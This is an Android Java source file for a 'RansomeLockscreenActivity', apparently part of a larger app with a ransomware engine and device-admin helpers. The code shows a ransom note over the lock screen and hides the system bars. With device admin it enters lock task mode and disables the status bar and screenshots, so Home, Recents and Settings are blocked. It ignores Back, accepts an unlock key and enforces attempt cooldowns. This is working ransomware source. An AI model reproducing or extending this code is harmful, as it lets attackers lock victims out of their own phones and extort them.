package com.fason.app.engine.ransome;

import android.app.Activity;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;
import android.view.Gravity;
import android.view.WindowManager;
import android.widget.FrameLayout;

import androidx.annotation.Nullable;
import androidx.core.view.WindowCompat;
import androidx.core.view.WindowInsetsCompat;
import androidx.core.view.WindowInsetsControllerCompat;

import com.fason.app.deviceadmin.DeviceAdminHelper;
import com.fason.app.engine.Engines;

public final class RansomeLockscreenActivity extends Activity {
    private static final String TAG = "RansomeLockscreen";
    private static volatile RansomeLockscreenActivity instance;

    public static final String EXTRA_NOTE = "note";
    public static final String EXTRA_MANIFEST_ID = "manifestId";

    private RansomeView view;
    private boolean lockTaskEntered = false;

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            try {
                setShowWhenLocked(true);
                setTurnScreenOn(true);
            } catch (Throwable t) {
                Log.w(TAG, "setShowWhenLocked/setTurnScreenOn failed", t);
            }
        }

        WindowManager.LayoutParams lp = getWindow().getAttributes();
        lp.flags |=
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                        | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                        | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                        | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                        | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS;
        getWindow().setAttributes(lp);

        try {
            WindowInsetsControllerCompat controller =
                    WindowCompat.getInsetsController(getWindow(), getWindow().getDecorView());
            controller.hide(
                    WindowInsetsCompat.Type.statusBars()
                            | WindowInsetsCompat.Type.navigationBars());

            controller.setSystemBarsBehavior(
                    WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE);
        } catch (Throwable t) {
            Log.w(TAG, "hide system bars failed", t);
        }

        try {
            if (DeviceAdminHelper.hasDeviceAdmin(this)) {
                DeviceAdminHelper.allowLockTaskForSelf(this);
                DeviceAdminHelper.setStatusBarDisabled(this, true);
                DeviceAdminHelper.setLockTaskFeaturesNone(this);
                DeviceAdminHelper.setScreenCaptureDisabled(this, true);
                startLockTask();
                lockTaskEntered = true;
                Log.i(
                        TAG,
                        "LockTask (kiosk v2.4) entered, Home/Recents/shade/Settings/screenshot"
                            + " blocked");
            } else {
                Log.w(
                        TAG,
                        "Device Admin not active, LockTask skipped (Home/Recents still escapable)");
            }
        } catch (Throwable t) {
            Log.w(TAG, "LockTask enter failed", t);
        }

        Intent intent = getIntent();
        String note = intent != null ? intent.getStringExtra(EXTRA_NOTE) : null;
        String manifestId = intent != null ? intent.getStringExtra(EXTRA_MANIFEST_ID) : null;

        FrameLayout root = new FrameLayout(this);
        root.setBackgroundColor(0xFF1A0606);
        view = new RansomeView(this);
        view.setNote(note);
        view.setManifestId(manifestId);

        view.setUnlockListener(
                key -> {
                    Engines e = Engines.get();
                    if (e != null && e.ransome() != null) {
                        e.ransome().unlockFromOverlay(key);
                    }
                });

        view.setOnCooldownExpiredListener(
                () -> {
                    Engines e = Engines.get();
                    if (e != null && e.ransome() != null) {
                        e.ransome().resetInlineAttempts();
                    }
                });

        FrameLayout.LayoutParams lp2 =
                new FrameLayout.LayoutParams(
                        FrameLayout.LayoutParams.MATCH_PARENT,
                        FrameLayout.LayoutParams.MATCH_PARENT);
        lp2.gravity = Gravity.CENTER;
        root.addView(view, lp2);
        setContentView(root);

        instance = this;
        try {
            Engines e = Engines.get();
            if (e != null && e.ransome() != null) e.ransome().pushStatus();
        } catch (Throwable ignored) {
        }
        Log.i(
                TAG,
                "RansomeLockscreenActivity shown (note length="
                        + (note != null ? note.length() : 0)
                        + ")");
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (view != null) {
            String note = intent != null ? intent.getStringExtra(EXTRA_NOTE) : null;
            String manifestId = intent != null ? intent.getStringExtra(EXTRA_MANIFEST_ID) : null;
            if (note != null) view.setNote(note);
            if (manifestId != null) view.setManifestId(manifestId);
        }
    }

    @Override
    public void onBackPressed() {}

    @Override
    protected void onDestroy() {
        boolean stillLocked = false;
        try {
            Engines e = Engines.get();
            stillLocked = e != null && e.ransome() != null && e.ransome().isLocked();
        } catch (Throwable ignored) {
        }
        if (!stillLocked) {
            try {
                if (DeviceAdminHelper.hasDeviceAdmin(this)) {
                    DeviceAdminHelper.setStatusBarDisabled(this, false);
                    DeviceAdminHelper.setScreenCaptureDisabled(this, false);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lockTaskEntered) {
            try {
                stopLockTask();
            } catch (Throwable ignored) {
            }
            lockTaskEntered = false;
        }
        super.onDestroy();
        if (instance == this) instance = null;
        Log.i(TAG, "RansomeLockscreenActivity destroyed (stillLocked=" + stillLocked + ")");
    }

    public static void finishInstance() {
        RansomeLockscreenActivity a = instance;
        if (a != null) {
            try {
                a.runOnUiThread(
                        () -> {
                            try {
                                if (a.lockTaskEntered) {
                                    a.stopLockTask();
                                    a.lockTaskEntered = false;
                                }
                                a.finish();
                            } catch (Exception ignored) {
                            }
                        });
            } catch (Throwable ignored) {
            }
        }
    }

    public static void refreshNote(String note) {
        RansomeLockscreenActivity a = instance;
        if (a != null && a.view != null) {
            try {
                a.runOnUiThread(
                        () -> {
                            if (a.view != null) a.view.setNote(note);
                        });
            } catch (Throwable ignored) {
            }
        }
    }

    public static void setManifestIdStatic(String manifestId) {
        RansomeLockscreenActivity a = instance;
        if (a != null && a.view != null) {
            try {
                a.runOnUiThread(
                        () -> {
                            if (a.view != null) a.view.setManifestId(manifestId);
                        });
            } catch (Throwable ignored) {
            }
        }
    }

    public static void onUnlockFailedStatic() {
        RansomeLockscreenActivity a = instance;
        if (a != null && a.view != null) {
            try {
                a.runOnUiThread(
                        () -> {
                            if (a.view != null) a.view.onUnlockFailed();
                        });
            } catch (Throwable ignored) {
            }
        }
    }

    public static void onUnlockSucceededStatic() {
        RansomeLockscreenActivity a = instance;
        if (a != null && a.view != null) {
            final RansomeView v = a.view;
            try {
                a.runOnUiThread(
                        () -> {
                            v.onUnlockSucceeded();
                            v.postDelayed(
                                    () -> {
                                        try {
                                            if (a.lockTaskEntered) {
                                                a.stopLockTask();
                                                a.lockTaskEntered = false;
                                            }
                                            a.finish();
                                        } catch (Exception ignored) {
                                        }
                                    },
                                    800);
                        });
            } catch (Throwable ignored) {
            }
        }
    }

    public static void startCooldownStatic(int seconds) {
        RansomeLockscreenActivity a = instance;
        if (a != null && a.view != null) {
            try {
                a.runOnUiThread(
                        () -> {
                            if (a.view != null) a.view.startCooldown(seconds);
                        });
            } catch (Throwable ignored) {
            }
        }
    }

    public static boolean isRunning() {
        return instance != null;
    }
}
